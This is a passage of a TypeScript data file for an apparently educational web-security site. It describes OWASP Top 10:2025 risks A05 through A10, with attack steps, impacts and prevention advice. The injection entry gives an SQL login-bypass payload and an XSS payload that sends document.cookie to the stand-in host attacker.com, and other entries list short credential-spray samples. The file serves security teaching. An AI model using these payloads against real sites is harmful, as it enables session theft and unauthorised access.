            code: `-- Payload:\n' OR '1'='1' --\n\n-- Resulting query:\nSELECT * FROM users WHERE username='' OR '1'='1' --' AND password='';`,
          },
        ],
        attackSteps: [
          "Inject malicious SQL into login forms or search fields.",
          "Manipulate `WHERE` conditions (`' OR '1'='1' --`) so authentication checks always evaluate true.",
          "Dump database contents and execute unauthorized queries to bypass login.",
        ],
        impact: [
          "Authentication bypass",
          "Admin account access",
          "Sensitive data leakage",
          "Database manipulation / deletion",
          "Full application compromise",
          "Privilege escalation",
        ],
        prevention: [
          "Use parameterised queries (Prepared Statements) and avoid dynamic SQL queries.",
          "Use ORM frameworks safely and validate/sanitise input.",
          "Apply least privilege to DB accounts and enable WAF protections.",
        ],
      },
      {
        slug: "xss-cross-site-scripting",
        title: "XSS (Cross-Site Scripting)",
        badge: "Stored · Reflected · DOM XSS",
        whatIsIt:
          "Cross-Site Scripting (XSS) happens when attackers inject malicious JavaScript code into a website, which then runs inside another user's browser—attacking users directly.",
        variants: [
          "Stored XSS → script saved in database",
          "Reflected XSS → script reflected in URL / request",
          "DOM XSS → script executed directly in browser DOM",
        ],
        codeBlocks: [
          {
            label: "Basic Probe",
            code: `<script>alert('Hacked')</script>`,
          },
          {
            label: "Cookie Theft Payload",
            code: `<script>document.location='http://attacker.com?cookie='+document.cookie</script>`,
          },
        ],
        attackSteps: [
          "Inject JavaScript into comments, profiles, search bars, or URL parameters.",
          "Steal `document.cookie` session tokens when victims load the page.",
          "Redirect users to fake login pages, pop phishing modals, or perform unauthorized actions as the victim.",
        ],
        impact: [
          "Session hijacking",
          "Cookie theft",
          "Account takeover",
          "Fake login popups / phishing",
          "Malware delivery",
          "Unauthorised actions executed as a victim",
        ],
        prevention: [
          "Sanitise and encode user input and validate output contexts strictly.",
          "Use Content Security Policy (CSP) and disable unsafe inline JavaScript.",
          "Use `HttpOnly` cookies, escape HTML/JavaScript properly, and avoid unsafe DOM sinks (`innerHTML`).",
        ],
      },
    ],
    relatedGlossarySlugs: ["sql-injection", "cross-site-scripting", "command-injection", "csrf"],
    hasFullUserNotes: true,
  },
  {
    rank: 6,
    code: "A06",
    slug: "a06",
    title: "Insecure Design",
    oneLine:
      "The design itself is flawed, so even perfect code stays unsafe.",
    mainFix:
      "Threat modelling and secure design patterns from the planning stage.",
    prevalence: "Growing",
    severity: "High",
    cweCount: "39",
    notableCwes: [
      "CWE-256 (Unprotected Storage of Credentials)",
      "CWE-269 (Improper Privilege Management)",
      "CWE-434 (Unrestricted Upload of File with Dangerous Type)",
      "CWE-501 (Trust Boundary Violation)",
      "CWE-522 (Insufficiently Protected Credentials)",
      "CWE-799 (Improper Control of Interaction Frequency)",
      "CWE-840 (Business Logic Errors)",
    ],
    notableCves: [
      "7,647 mapped CVEs across 729,882 occurrences (1.86% avg / 22.18% max incidence; avg weighted exploit 6.96 / impact 4.05)",
      "Q&A password recovery flaws, cinema bulk-booking bypasses & retail scalper bot abuse",
    ],
    changeFrom2021: "Moved #4 → #6 (Supply Chain & Misconfiguration rose above it)",
    changeDirection: "down",
    whatIsIt:
      "Insecure Design represents missing or ineffective control design—flaws in requirements, architecture, business logic, or tenant segregation before a single line of code is written. Unlike implementation defects, an insecure design cannot be fixed by a perfect implementation because the required security controls were never designed.",
    whatsNew2025:
      "Slid from #4 to #6 in 2025 as industry adoption of threat modeling improved while Security Misconfiguration (#2) and Software Supply Chain Failures (#3) surged—reinforcing pre-code Secure by Design across three pillars: Requirements & Resource Management, Secure Design, and a Secure Development Lifecycle (OWASP SAMM).",
    examples: [
      "Knowledge-based Q&A password recovery (prohibited by NIST 800-63b & OWASP ASVS)",
      "Cinema chain group discount capped at 15 seats without deposit rules, letting an attacker book 600 seats across cinemas at once",
      "Retail e-commerce product drops lacking anti-bot rules, allowing scalper bots to buy out GPUs within seconds",
      "Missing tenant segregation or unlimited OTP/coupon reuse",
    ],
    tools: ["OWASP SAMM", "OWASP Threat Dragon", "OWASP ASVS", "STRIDE"],
    commonAttacks: [
      {
        name: "Workflow & business logic abuse",
        detail: "Abusing missing state-change constraints (e.g., booking 600 cinema seats in a few requests or repeatedly redeeming coupons).",
      },
      {
        name: "Scalper bots & missing rate limiting",
        detail: "Automated bots exhausting stock within seconds of launch or brute-forcing OTPs/logins without throttling.",
      },
      {
        name: "Insecure credential recovery (Q&A flows)",
        detail: "Exploiting security questions/answers where facts are shared or easily researched, violating NIST 800-63b.",
      },
      {
        name: "Cross-tenant & trust boundary violations",
        detail: "Accessing or modifying another tenant's data because tenant isolation was omitted in the architecture.",
      },
      {
        name: "Race conditions",
        detail: "Exploiting concurrent timing flaws across wallet, refund, or inventory updates.",
      },
    ],
    impacts: [
      "Financial loss, inventory lockouts, and fraudulent transactions",
      "System abuse without traditional implementation bugs",
      "Unauthorized resource consumption and DoS",
      "Cross-tenant data misuse and reputational damage",
    ],
    prevention: [
      "Establish a Secure Development Lifecycle (`OWASP SAMM`) with AppSec reviews, threat modeling in story refinement, and a paved-road library of secure design patterns.",
      "Capture confidentiality, integrity, availability, and authenticity requirements alongside technical misuse-cases during planning.",
      "Integrate plausibility checks, domain logic invariants, and anti-bot controls across every tier (frontend to backend).",
      "Replace prohibited Q&A recovery flows with modern standards (`NIST 800-63b`, `OWASP ASVS`), segregate tenants by design, and write unit/integration tests verifying critical flows match the threat model.",
    ],
    subTopics: [
      {
        slug: "no-rate-limiting-brute-force",
        title: "No Rate Limiting (Brute Force)",
        badge: "Unlimited Attempts Design Flaw",
        whatIsIt:
          "No Rate Limiting happens when login pages or APIs do not restrict the number of requests or attempts a user can make, allowing attackers to try unlimited passwords, OTPs, or requests until one succeeds.",
        examples: [
          "Unlimited login attempts",
          "Unlimited OTP requests",
          "Unlimited API calls",
        ],
        codeBlock: `admin:123456\nadmin:password\nadmin:qwerty\n\nThousands of automated attempts until one works.`,
        attackSteps: [
          "Run automated password guessing or OTP enumeration bots at high speed.",
          "Launch credential stuffing attacks using breached password lists.",
          "Flood sensitive APIs repeatedly without hitting throttling defenses.",
        ],
        impact: [
          "Account takeover",
          "Admin compromise",
          "Service disruption (DoS)",
          "Mass login abuse",
          "Credential stuffing attacks",
          "Resource exhaustion",
        ],
        prevention: [
          "Implement per-IP/account rate limiting and throttling.",
          "Enforce temporary account lockouts and CAPTCHA after failed attempts.",
          "Require MFA (Multi-Factor Authentication), monitor suspicious login spikes, and apply device fingerprinting.",
        ],
      },
      {
        slug: "business-logic-abuse",
        title: "Business Logic Abuse",
        badge: "Flawed Workflow / Rule Design",
        whatIsIt:
          "Business Logic Abuse happens when attackers exploit flaws in application workflows or business rules instead of technical bugs. The system works as designed, but the design itself can be abused.",
        examples: [
          "Reusing one-time discount coupons multiple times",
          "Bypassing payment verification steps",
          "Abusing refund systems",
          "Manipulating order prices or quantities",
        ],
        attackSteps: [
          "Apply a coupon meant for one-time use repeatedly when the server lacks atomic redemption locking.",
          "Skip verification steps in multi-page payment or onboarding flows.",
          "Modify negative quantities, prices, or exploit refund edge cases.",
        ],
        impact: [
          "Financial loss",
          "Unauthorised discounts / refunds",
          "Inventory abuse",
          "Privilege misuse",
          "Business process compromise",
          "Fraudulent transactions",
        ],
        prevention: [
          "Validate complete workflows and state transitions server-side.",
          "Expire one-time coupons/tokens atomically inside database transactions.",
          "Perform abuse-case testing, add business rule invariants, and restrict repeated high-value actions.",
        ],
      },
    ],
    relatedGlossarySlugs: ["insecure-design", "stride-threat-modeling", "shift-left-right-security", "race-condition"],
    hasFullUserNotes: true,
  },
  {
    rank: 7,
    code: "A07",
    slug: "a07",
    title: "Authentication Failures",
    oneLine:
      "Weak login or session handling lets attackers pose as users.",
    mainFix:
      "Multi-factor authentication, strong passwords, safe session handling.",
    prevalence: "Medium",
    severity: "Critical",
    cweCount: "36",
    notableCwes: [
      "CWE-259 (Use of Hard-coded Password)",
      "CWE-287 (Improper Authentication)",
      "CWE-297 (Improper Validation of Certificate with Host Mismatch)",
      "CWE-384 (Session Fixation)",
      "CWE-798 (Use of Hard-coded Credentials)",
    ],
    notableCves: [
      "7,147 mapped CVEs across 1,120,673 occurrences (2.92% avg / 15.80% max incidence; avg weighted exploit 7.69 / impact 4.44)",
      "Hybrid password-increment spraying (Winter2025 → Winter2026), Single Logout (SLO) gaps & hardcoded credential CVEs",
    ],
    changeFrom2021: "Retained at #7 · Renamed to Authentication Failures (36 CWEs)",
    changeDirection: "same",
    whatIsIt:
      "Authentication Failures occur when an application lets an attacker trick the system into treating an invalid or wrong user as legitimate—due to weak passwords, missing/bypassable MFA, hardcoded credentials, exposed session IDs, or broken session/SSO logout invalidation.",
    whatsNew2025:
      "Kept #7 from 2021 with a clarifying rename from 'Identification and Authentication Failures' to 'Authentication Failures' across 36 mapped CWEs, emphasizing hybrid credential stuffing (incremental password mutations like Winter2025 → Winter2026), NIST 800-63b modern password guidance (no forced rotation unless breached), and Single Sign-On / Single Logout (SLO) session termination.",
    examples: [
      "Hybrid credential stuffing / spray increments (Password1! → Password2!, Winter2025 → Winter2026, ILoveMyDog6 → ILoveMyDog7)",
      "Logging out of one SSO app while mail/docs remain active on a shared/public browser (broken Single Logout)",
      "Session IDs exposed in URLs, reused across logins, or default admin:admin credentials left enabled",
      "Account enumeration via different error responses on login, registration, or password reset",
    ],
    attackCodeBlocks: [
      {
        label: "Hybrid Credential Stuffing / Incremental Spray",
        code: `Winter2025  ->  Winter2026\nILoveMyDog6 ->  ILoveMyDog7\nPassword1!  ->  Password2!  ->  Password3!`,
      },
    ],
    commonAttacks: [
      {
        name: "Hybrid credential stuffing & password spraying",
        detail: "Incrementing or mutating leaked passwords (e.g., `Winter2025` to `Winter2026`) or testing common passwords across thousands of accounts.",
      },
      {
        name: "Automated brute force without throttling",
        detail: "Using the login endpoint as a password oracle when automated scripts are not blocked or rate-limited.",
      },
      {
        name: "Session fixation, URL token leakage & broken SLO",
        detail: "Exposing session IDs in URLs, reusing pre-login session tokens, or failing to invalidate all SSO apps on logout.",
      },
      {
        name: "Account enumeration & weak recovery fallbacks",
        detail: "Distinguishing valid usernames via verbose login/reset messages or exploiting weak MFA fallbacks and security questions.",
      },
    ],
    impacts: [
      "Account takeover and admin compromise",
      "Unauthorized access via stale or shared-PC SSO sessions",
      "Session hijacking and privilege escalation",
      "Widespread identity theft from leaked credential reuse",
    ],
    prevention: [
      "Enforce Multi-Factor Authentication (MFA / Passkeys) with strong, phishing-resistant factors—never weak fallback channels.",
      "Follow `NIST 800-63b` (Section 5.1.1): ban default/weak/breached passwords (`Have I Been Pwned`), encourage password managers, and do not force arbitrary rotation unless a breach is suspected.",
      "Harden login, registration, and recovery against enumeration with uniform error messages (`Invalid username or password.`), and rate-limit/delay failures without causing DoS.",
      "Use a server-side session manager generating high-entropy session IDs on login (never in URLs), enforce idle/absolute/SLO timeouts, and strictly verify JWT `aud`, `iss`, and `scope` claims.",
    ],
    subTopics: [
      {
        slug: "weak-password-policy",
        title: "Weak Password Policy",
        badge: "Predictable Credentials",
        whatIsIt:
          "Weak Password Policy happens when applications allow users to create easy, predictable, or commonly used passwords—making brute-force and credential stuffing attacks trivial.",
        examples: [
          "123456",
          "password",
          "qwerty",
          "Short passwords without length/breach checks",
        ],
        codeBlock: `admin / password123`,
        attackSteps: [
          "Guess common passwords or run password spraying across active accounts.",
          "Replay leaked credential databases across multiple platforms (credential stuffing).",
          "Exploit password reuse and crack weak passwords rapidly.",
        ],
        impact: [
          "Account takeover",
          "Admin access compromise",
          "Data breaches",
          "Unauthorized transactions",
          "Credential reuse attacks",
          "Lateral movement inside organizations",
        ],
        prevention: [
          "Require long passwords (12+ characters) and check passwords against breach databases.",
          "Enable MFA (Multi-Factor Authentication) and lock accounts cleanly after repeated failures.",
          "Prevent password reuse and encourage password managers.",
        ],
      },
      {
        slug: "session-hijacking",
        title: "Session Hijacking",
        badge: "Cookie & Token Impersonation",
        whatIsIt:
          "Session Hijacking happens when attackers steal or reuse a valid user session token/cookie to impersonate the victim without knowing their password—hijacking the victim's active session.",
        examples: [
          "Stolen session cookies via XSS",
          "Predictable session IDs",
          "Session fixation",
        ],
        codeBlock: `Cookie: sessionid=abc123xyz\n// If stolen, attacker takes over the active session without logging in.`,
        attackSteps: [
          "Steal session cookies using XSS payloads.",
          "Intercept tokens sent over unencrypted HTTP networks.",
          "Exploit predictable session IDs or execute session fixation attacks.",
          "Replay stolen cookies/tokens to impersonate authenticated users.",
        ],
        impact: [
          "Account takeover",
          "Unauthorized access",
          "Privilege escalation",
          "Sensitive data exposure",
          "Persistent attacker access",
          "Session abuse",
        ],
        prevention: [
          "Set `HttpOnly`, `Secure`, and `SameSite` attributes on every session cookie and enforce HTTPS everywhere.",
          "Regenerate session IDs cleanly immediately after login.",
          "Enforce short session expiration, require MFA for sensitive actions, and detect anomalous session behavior.",
        ],
      },
    ],
    relatedGlossarySlugs: ["authentication-vs-authorization", "mfa", "session-hijacking", "passkeys-fido2"],
    hasFullUserNotes: true,
  },
  {
    rank: 8,
    code: "A08",
    slug: "a08",
    title: "Software or Data Integrity Failures",
    oneLine:
      "Code or data is trusted without checking it was not changed (for example unsafe deserialisation).",
    mainFix:
      "Verify signatures and integrity. Never deserialise untrusted data.",
    prevalence: "Growing",
    severity: "Critical",
    cweCount: "14",
    notableCwes: [
      "CWE-502 (Deserialization of Untrusted Data)",
      "CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)",
      "CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)",
    ],
    notableCves: [
      "3,331 mapped CVEs across 501,327 occurrences (2.75% avg / 8.98% max incidence; avg weighted exploit 7.11 / impact 4.79)",
      "Java serialized 'rO0' Spring Boot RCE, unsigned router/IoT firmware updates & DNS CNAME third-party cookie theft",
    ],
    changeFrom2021: "Retained at #8 · Focused on trust boundaries, updates & artifact integrity",
    changeDirection: "same",
    whatIsIt:
      "Software or Data Integrity Failures occur when code, infrastructure, or serialized data fails to maintain trust boundaries or verify signatures/integrity—blindly trusting auto-updaters, untrusted CDNs/packages, external DNS mappings, or serialized client objects at a lower architectural level than Software Supply Chain Failures (A03).",
    whatsNew2025:
      "Continues at #8 with a clarified name ('Software or Data Integrity Failures' instead of 'and Data Integrity Failures') and 14 mapped CWEs, sharply distinguishing code/data artifact verification from broader supply-chain ecosystem risk (A03).",
    examples: [
      "Mapping `support.myCompany.com` via DNS to an external vendor (`myCompany.SupportProvider.com`), leaking parent domain auth cookies",
      "Unsigned router/IoT device firmware and auto-updaters applying unverified updates",
      "Downloading an unsigned package from a random site instead of a vetted package registry",
      "Serializing React/Spring Boot user state (`rO0...` Java Base64 signature) abused via `Java Deserialization Scanner` for RCE",
    ],
    attackCodeBlocks: [
      {
        label: "Java Serialized Payload Signature (Base64)",
        code: `rO0ABXNyAB... // Java Object Serialization magic header (AC ED 00 05)\n// If parsed without integrity verification / allowlists → Remote Code Execution (RCE)`,
      },
    ],
    commonAttacks: [
      {
        name: "Insecure deserialization (e.g., `rO0` Java gadget chains)",
        detail: "Tampering with serialized session/object state sent by clients to achieve privilege escalation or Remote Code Execution.",
      },
      {
        name: "Unsigned firmware & auto-update hijacking",
        detail: "Distributing trojanized updates to routers, clients, or agents that skip digital signature verification.",
      },
      {
        name: "Untrusted web/CDN/DNS inclusion",
        detail: "CNAME-mapping subdomains or loading external scripts without SRI/isolation, letting external providers steal cookies or run code.",
      },
      {
        name: "Unvetted package installation & CI/CD tampering",
        detail: "Installing unsigned libraries outside trusted registries or modifying artifacts across unsegregated build pipelines.",
      },
    ],
    impacts: [
      "Remote Code Execution (RCE)",
      "Cross-user session hijacking via exposed domain cookies",
      "Persistent device/firmware compromise with no safe remediation",
      "Full application takeover & data tampering",
    ],
    prevention: [
      "Verify digital signatures or cryptographic hashes so software, firmware, updates, and data come unaltered from expected sources.",
      "Consume dependencies (`npm`, `Maven`) strictly from vetted registries or an internal known-good repository, and avoid insecure third-party domain cookie sharing.",
      "Enforce code/configuration reviews plus strong segregation and access control inside CI/CD build and deploy pipelines.",
      "Never accept unsigned or unencrypted serialized objects from untrusted clients—use data-only formats (JSON) with integrity signatures and strict type allowlists.",
    ],
    subTopics: [
      {
        slug: "data-tampering-mitm",
        title: "Data Tampering (MITM & Request Manipulation)",
        badge: "Price / Field Tampering",
        whatIsIt:
          "Data Tampering happens when attackers modify requests or responses between the client and server to change application behaviour—commonly via Man-in-the-Middle (MITM) interception or proxy manipulation in Burp Suite.",
        examples: [
          "Changing hidden HTML form values",
          "Modifying API JSON request bodies",
          "Altering item prices or quantities",
          "Changing user roles in payloads",
        ],
        codeBlocks: [
          {
            label: "Original Request",
            code: `{\n  "price": 1000,\n  "quantity": 1\n}`,
          },
          {
            label: "Modified Request (Attacker buys product for ₹10 instead of ₹1000)",
            code: `{\n  "price": 10,\n  "quantity": 1\n}`,
          },
        ],
        attackSteps: [
          "Intercept requests between browser/app and server using proxies (Burp Suite) or MITM over HTTP.",
          "Alter hidden form values, prices, quantities, or role parameters inside the payload.",
          "Forward the tampered request to abuse missing server-side validation.",
        ],
        impact: [
          "Financial fraud and order/payment manipulation",
          "Privilege escalation and unauthorized access",
          "Business logic abuse",
          "Sensitive data modification",
        ],
        prevention: [
          "Never trust client-side prices, roles, or state values—always look up and validate them server-side.",
          "Enforce HTTPS/TLS everywhere and implement cryptographic signatures or HMAC integrity checks on critical parameters.",
          "Apply strict authorization checks and log sensitive mutations.",
        ],
      },
      {
        slug: "unsafe-deserialization",
        title: "Unsafe Deserialization",
        badge: "Untrusted Object Reconstruction",
        whatIsIt:
          "Unsafe Deserialization happens when an application accepts and converts untrusted serialized data back into live objects without validation—letting attackers alter object properties or trigger Remote Code Execution (RCE).",
        codeBlocks: [
          {
            label: "Original Serialized Object",
            code: `{\n  "user": "raju",\n  "role": "user"\n}`,
          },
          {
            label: "Modified Object (Privilege Escalation if deserialised without validation)",
            code: `{\n  "user": "raju",\n  "role": "admin"\n}`,
          },
        ],
        attackSteps: [
          "Capture serialized cookies, session blobs, or API payloads.",
          "Modify object values (like `\"role\": \"admin\"`) or embed gadget-chain payloads.",
          "Send tampered serialized input back so deserialization triggers authentication bypass or RCE.",
        ],
        impact: [
          "Remote Code Execution (RCE)",
          "Authentication bypass and privilege escalation",
          "Server compromise",
          "Sensitive data manipulation",
          "Full application takeover",
        ],
        prevention: [
          "Avoid deserializing untrusted data; prefer data-only JSON formats over native binary object serialization.",
          "Verify cryptographic signatures / integrity tokens before parsing serialized blobs.",
          "Enforce strict type checking, validate object structure, restrict dangerous gadget classes, and update serialization libraries.",
        ],
      },
    ],
    relatedGlossarySlugs: ["insecure-deserialization", "supply-chain-attack", "zero-trust"],
    hasFullUserNotes: true,
  },
  {
    rank: 9,
    code: "A09",
    slug: "a09",
    title: "Security Logging and Alerting Failures",
    oneLine:
      "Attacks go unnoticed because events are not logged or nobody is alerted.",
    mainFix: "Log security events, set alerts, and have a response plan.",
    prevalence: "Medium",
    severity: "Medium–High",
    cweCount: "5",
    notableCwes: [
      "CWE-117 (Improper Output Neutralization for Logs)",
      "CWE-532 (Insertion of Sensitive Information into Log File)",
      "CWE-778 (Insufficient Logging)",
    ],
    notableCves: [
      "723 mapped CVEs across 260,288 occurrences (3.91% avg / 11.33% max incidence; avg weighted exploit 7.19 / impact 2.65)",
      "7-year health plan breach (3.5M children), 10-year Indian airline cloud breach & £20M GDPR airline fine (400k payment records)",
    ],
    changeFrom2021: "Retained at #9 · Expanded focus on Alerting, SOC Playbooks & Real-Time Response",
    changeDirection: "same",
    whatIsIt:
      "Security Logging & Alerting Failures occur when an application fails to record security events, corrupts or leaks sensitive data in logs, stores logs only locally, or lacks actionable alerting and SOC playbooks—preventing defenders from detecting and stopping active attacks in time.",
    whatsNew2025:
      "Retained #9 via community survey voting (since logging gaps rarely generate CVEs—only 723 mapped) with a refined name emphasizing that logging without effective alerting, false-positive tuning, and response playbooks leaves breaches invisible for years.",
    examples: [
      "Health plan provider breached undetected for 7+ years (2013 onward), leaking 3.5M+ children's records until notified externally",
      "Penetration tests & DAST scans (`Burp`, `OWASP ZAP`) triggering zero SOC alerts",
      "Logging sensitive PII/PHI/secrets (`CWE-532`) or unencoded user input (`CWE-117` log injection)",
      "Alert fatigue from excessive false positives causing SOC analysts to miss genuine attacks",
    ],
    tools: ["ELK Stack", "OWASP ModSecurity CRS", "Splunk", "Wazuh"],
    commonAttacks: [
      {
        name: "Long-term silent breaches & delayed discovery",
        detail: "Attackers persisting for months or years (e.g., 7-year health portal or 10-year airline breaches) without triggering alerts.",
      },
      {
        name: "Undetected automated scans & brute force",
        detail: "Running DAST tools (`Burp`/`ZAP`) or 10,000 password attempts with missing, inconsistent, or local-only logs.",
      },
      {
        name: "Log injection & sensitive data exposure",
        detail: "Forging log entries (`CWE-117`) when logs lack output encoding, or harvesting leaked tokens/PII (`CWE-532`) from verbose logs.",
      },
      {
        name: "SOC alert overload & missing playbooks",
        detail: "High false-positive noise or outdated incident playbooks masking critical intrusion alerts until damage escalates.",
      },
    ],
    impacts: [
      "Multi-year attacker dwell times discovered only by third parties",
      "Massive regulatory penalties (e.g., £20M GDPR fines for exposed payment records)",
      "Broken forensic audit trails and unrecoverable tampered local logs",
      "SOC fatigue and delayed incident containment",
    ],
    prevention: [
      "Log all logins, failed logins, access control failures, server-side input validation failures, and high-value security control outcomes with sufficient user context and retention.",
      "Encode log outputs (`CWE-117`), redact PII/secrets (`CWE-532`), and protect integrity using centralized append-only storage (`ELK Stack`, `Splunk`, `Wazuh`).",
      "Deploy `honeytokens` (unused trap records/identities), behavioral analytics, and `OWASP ModSecurity Core Rule Set` / SIEM rules tuned to cut false positives.",
      "Adopt an incident response plan (`NIST 800-61r2`), keep SOC escalation playbooks current, fail closed by rolling back erroring transactions, and train devs to recognize and report attacks.",
    ],
    subTopics: [
      {
        slug: "brute-force-without-detection",
        title: "Brute Force Without Detection",
        badge: "Blind Authentication Endpoint",
        whatIsIt:
          "This happens when applications fail to log, monitor, or alert repeated failed login attempts—allowing brute-force and credential stuffing attacks to keep guessing passwords unnoticed.",
        examples: ["Attacker tries 1000 passwords/hour, but zero alert is triggered."],
        attackSteps: [
          "Repeated failed login attempts against auth portals.",
          "Password spraying (trying one common password across many accounts).",
          "Credential stuffing using leaked passwords and silent automated bot logins.",
        ],
        impact: [
          "Admin account compromise",
          "Undetected unauthorized access",
          "Data breaches",
          "Long-term attacker persistence",
          "Privilege escalation",
          "Internal lateral movement",
        ],
        prevention: [
          "Enable authentication logging and monitor failed login spikes.",
          "Generate real-time SIEM alerts (`Splunk`, `Wazuh`, `Fail2Ban`).",
          "Apply account lockouts, rate limiting, and MFA.",
        ],
        tools: ["Splunk", "Wazuh", "Fail2Ban"],
      },
      {
        slug: "silent-attacks",
        title: "Silent Attacks",
        badge: "Slow-and-Low Evasion",
        whatIsIt:
          "Silent attacks occur when attackers carry out malicious actions without triggering logs, alerts, or monitoring systems—letting an intrusion remain invisible for weeks or months.",
        examples: [
          "Attacker steals data slowly over weeks to stay beneath alert thresholds.",
        ],
        attackSteps: [
          "Disable or tamper with local logs intentionally.",
          "Operate below static detection thresholds using slow-and-low extraction.",
          "Exploit unmonitored endpoints or avoid noisy alert triggers.",
        ],
        impact: [
          "Undetected security breaches",
          "Long-term attacker persistence",
          "Data exfiltration",
          "Privilege escalation",
          "Delayed incident response",
          "Greater financial and reputational damage",
        ],
        prevention: [
          "Implement centralized immutable logging and protect log integrity.",
          "Enable real-time alerting, behavioral anomaly detection, and SIEM/SOC monitoring.",
          "Set detection baselines and review audit logs regularly.",
        ],
      },
    ],
    relatedGlossarySlugs: ["siem", "soc", "incident-response"],
    hasFullUserNotes: true,
  },
  {
    rank: 10,
    code: "A10",
    slug: "a10",
    title: "Mishandling of Exceptional Conditions",
    oneLine:
      "Errors are handled badly, so the app leaks data, crashes or fails open. NEW in 2025.",
    mainFix:
      "Central exception handling, fail securely, no debug details shown to users.",
    prevalence: "Medium",
    severity: "High",
    cweCount: "24",
    notableCwes: [
      "CWE-209 (Generation of Error Message Containing Sensitive Information)",
      "CWE-234 (Failure to Handle Missing Parameter)",
      "CWE-274 (Improper Handling of Insufficient Privileges)",
      "CWE-476 (NULL Pointer Dereference)",
      "CWE-636 (Not Failing Securely — 'Failing Open')",
    ],
    notableCves: [
      "3,416 mapped CVEs across 769,581 occurrences (2.95% avg / 20.67% max incidence; avg weighted exploit 7.11 / impact 3.81)",
      "File-upload exception resource exhaustion DoS, verbose DB error SQLi reconnaissance & non-atomic financial debit/credit failures",
    ],
    changeFrom2021: "NEW Category in 2025",
    changeDirection: "new",
    whatIsIt:
      "Mishandling of Exceptional Conditions happens when programs fail across any of three stages: preventing abnormal inputs/states, detecting an unusual condition while it occurs, or recovering cleanly (failing closed) afterward—causing crashes, resource exhaustion, state corruption, auth bypasses, or sensitive error leaks.",
    whatsNew2025:
      "Brand-new #10 category in OWASP Top 10:2025 containing 24 mapped CWEs previously lumped under overly broad code quality weaknesses—giving dedicated architectural focus to fail-closed behavior, atomic rollbacks, resource quotas, and centralized error handling.",
    examples: [
      "File-upload handlers catching exceptions without releasing locks/handles until memory/file descriptors exhaust (DoS)",
      "Verbose database errors returned to browsers letting attackers map query syntax to craft SQL injection",
      "Interrupting a multi-step transfer (`debit → credit → log`) without atomic rollback—draining accounts or enabling double-credit race conditions",
    ],
    tools: ["Sentry", "Datadog", "Bugsnag", "Burp Suite", "OWASP ZAP"],
    commonAttacks: [
      {
        name: "Partial-transaction corruption & fail-open bypasses",
        detail: "Disrupting network/execution mid-flow (`debit → credit`) when catch blocks skip atomic rollback or fail open.",
      },
      {
        name: "Resource & lock exhaustion (Denial of Service)",
        detail: "Repeatedly triggering upload/stream exceptions that leak open handles, memory, or threads until the service crashes.",
      },
      {
        name: "Verbose error & stack-trace reconnaissance",
        detail: "Forcing unhandled SQL/type/null exceptions (`CWE-476`, `CWE-209`) to harvest DB queries, paths, and library versions.",
      },
    ],
    impacts: [
      "Account drains, double-spend race conditions, and corrupted state",
      "Service outages from memory/descriptor exhaustion or null dereferences",
      "Fail-open authorization/authentication bypasses",
      "Faster SQL injection & exploit crafting via verbose internal error leaks",
    ],
    prevention: [
      "Catch and handle errors right where they occur, return generic understandable messages to users, log full context safely, and add a consistent centralized/global exception handler.",
      "Always fail closed and roll back transactions atomically on failure—never try to salvage a half-completed transaction.",
      "Enforce strict input validation, rate limits, throttling, and resource quotas everywhere ('nothing in IT should be limitless').",
      "Summarize repeated identical error floods as rate metrics for `A09` monitoring, and verify resilience through threat modeling, SAST, stress, performance, and penetration testing.",
    ],
    subTopics: [
      {
        slug: "stack-trace-exposure",
        title: "Stack Trace Exposure",
        badge: "Verbose Crash Leak",
        whatIsIt:
          "Stack trace exposure happens when an application displays detailed internal error messages (stack traces) directly to users during crashes or exceptions—leaking sensitive technical architecture.",
        examples: [
          "Sending invalid input causes an app to return a full Python / Java / Node stack trace in the browser response.",
        ],
        attackSteps: [
          "Send malformed types, unexpected nulls, or out-of-range parameters to trigger unhandled exceptions.",
          "Extract filesystem paths, database connection details, framework/library versions, internal code structure, and function names from the crash output.",
        ],
        impact: [
          "Information disclosure",
          "Easier vulnerability discovery",
          "Database exposure clues",
          "Path disclosure",
          "Better attacker reconnaissance",
          "Faster exploit development",
        ],
        prevention: [
          "Disable verbose error messages and debug mode in production.",
          "Return generic user-facing error responses with a support trace ID only.",
          "Log detailed stack traces securely server-side via centralized exception handling.",
        ],
        tools: ["Sentry", "Bugsnag", "Datadog"],
      },
      {
        slug: "information-leakage",
        title: "Information Leakage",
        badge: "DB & Config Reconnaissance",
        whatIsIt:
          "Information leakage happens when an application exposes sensitive internal details through error messages, debug responses, verbose banners, or bad configurations instead of hiding internals.",
        codeBlock: `MySQL syntax error near 'SELECT ...'\n\nNow the attacker knows the exact backend DB engine & query structure.`,
        attackSteps: [
          "Probe endpoints using fuzzers or invalid characters in `Burp Suite` / `OWASP ZAP`.",
          "Collect leaked database engine types, server technologies, file paths, framework versions, and occasional API keys/configs.",
        ],
        impact: [
          "Technology disclosure",
          "Easier exploit development",
          "Database reconnaissance",
          "Internal path exposure",
          "Better attack planning",
          "Higher attack success rate",
        ],
        prevention: [
          "Return generic error messages and hide stack traces and raw DB errors.",
          "Disable debug mode in production and remove sensitive HTTP version banners/headers.",
          "Log detailed errors safely server-side using centralised exception handling.",
        ],
        tools: ["Sentry", "Burp Suite", "OWASP ZAP"],
      },
    ],
    relatedGlossarySlugs: ["mishandling-exceptional-conditions", "security-misconfiguration", "attack-surface"],
    hasFullUserNotes: true,
  },
];

export function getOwaspWebRiskBySlug(slug: string): OwaspWebRisk | undefined {
  return OWASP_WEB_2025_RISKS.find(
    (risk) => risk.slug.toLowerCase() === slug.toLowerCase(),
  );
}
